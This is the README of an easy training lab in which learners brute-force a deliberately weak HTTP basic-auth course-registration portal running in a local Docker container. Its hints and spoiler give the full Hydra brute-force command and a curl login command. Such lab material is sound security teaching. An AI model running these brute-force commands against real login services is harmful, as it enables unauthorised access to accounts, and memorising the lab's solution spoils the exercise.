# Course Registration Access

![easy](https://img.shields.io/badge/difficulty-easy-3fb950) ![category](https://img.shields.io/badge/category-basics-1f6feb)

Brute-force a weak course-registration HTTP basic-auth portal with Hydra.

---

## Quick start

```bash
docker compose up -d          # start the lab
docker compose exec toolbox bash   # get your attack shell
```

From your host the target is exposed on:

- <http://localhost:8080>  (container port `8080`)

From inside the toolbox use the hostname `lab`, e.g. `curl http://lab:8080/`.

When you're done:

```bash
docker compose down -v
```

## Objectives

- Target a weak registration portal with bounded Hydra.
- Retrieve the registration flag after auth.

## Tasks

1. Confirm http://lab:8080 returns 401 without credentials.
2. Brute-force user student with passwords.txt.

## Success criteria

- Authenticate as student and submit CR{***REDACTED***}.

## Tools

`hydra`, `curl`

All of these are preinstalled in the toolbox image unless noted in
[docs/TOOLBOX.md](../../docs/TOOLBOX.md).

## Hints

<details><summary>Hint 1</summary>

Username is student.

</details>

<details><summary>Hint 2</summary>

Use the supplied passwords.txt only.

</details>

<details><summary>Hint 3</summary>

Try: hydra -l student -P passwords.txt lab http-get / -s 8080

</details>

<details><summary>Hint 4</summary>

curl -u student:<password> http://lab:8080/

</details>

## Submitting your flag

Flags are **not** stored in this repo in plaintext. Check your answer:

```bash
./verify.sh 'CR{your_answer_here}'
```

<details><summary><b>Spoiler:</b> solution approach (click to reveal)</summary>

```
hydra -l student -P /challenges/basics-course-register/passwords.txt lab http-get / -s 8080
```

</details>

---

<sub>Lab ID: `basics-course-register` · Part of the [CyberRange](https://github.com/) lab collection.</sub>
